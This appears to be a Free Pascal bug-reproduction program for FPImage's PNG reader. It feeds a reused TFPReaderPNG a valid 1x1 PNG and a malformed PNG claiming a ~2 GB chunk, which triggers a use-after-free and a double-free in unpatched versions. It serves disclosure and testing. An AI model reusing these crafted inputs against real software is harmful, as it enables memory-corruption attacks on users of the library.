program repro_png_chunk_uaf;
{$mode objfpc}{$H+}
uses SysUtils, Classes, FPImage, FPReadPNG;
const
  // Minimal valid 1x1 RGB PNG chunk header (CLength=13, truncated after IHDR CRC is enough to allocate acapacity=13)
  cSmallPng: array[0..32] of Byte = (
    $89,$50,$4E,$47,$0D,$0A,$1A,$0A,
    $00,$00,$00,$0D, $49,$48,$44,$52,
    $00,$00,$00,$01, $00,$00,$00,$01, $08,$02,$00,$00,$00,
    $90,$77,$53,$DE
  );
  // 33-byte malformed PNG claiming CLength = $7F00000D (~2.13 GB)
  cBadOomPng: array[0..32] of Byte = (
    $89,$50,$4E,$47,$0D,$0A,$1A,$0A,
    $7F,$00,$00,$0D, $49,$48,$44,$52,
    $00,$00,$00,$04, $00,$00,$00,$04, $08,$02,$00,$00,$00,
    $00,$00,$00,$00
  );
var
  R: TFPReaderPNG;
  Img: TFPMemoryImage;
  MS: TMemoryStream;
begin
  R := TFPReaderPNG.Create;
  Img := TFPMemoryImage.Create(0, 0);
  MS := TMemoryStream.Create;
  try
    // 1) Allocate chunk.data (acapacity = 13)
    MS.WriteBuffer(cSmallPng[0], SizeOf(cSmallPng)); MS.Position := 0;
    try Img.LoadFromStream(MS, R); except on E: Exception do WriteLn('step1: ', E.ClassName, ': ', E.Message); end;
    // 2) Trigger huge GetMem after freemem(data) without resetting data/acapacity
    MS.Clear; MS.WriteBuffer(cBadOomPng[0], SizeOf(cBadOomPng)); MS.Position := 0;
    try Img.LoadFromStream(MS, R); except on E: Exception do WriteLn('step2: ', E.ClassName, ': ', E.Message); end;
    // 3) Reuse reader: reads into freed chunk.data if unpatched (UAF)
    MS.Clear; MS.WriteBuffer(cSmallPng[0], SizeOf(cSmallPng)); MS.Position := 0;
    try Img.LoadFromStream(MS, R); except on E: Exception do WriteLn('step3: ', E.ClassName, ': ', E.Message); end;
  finally
    MS.Free;
    Img.Free;
    // 4) Double-free (Runtime error 204 under -gh) if unpatched
    R.Free;
  end;
  WriteLn('DONE');
end.
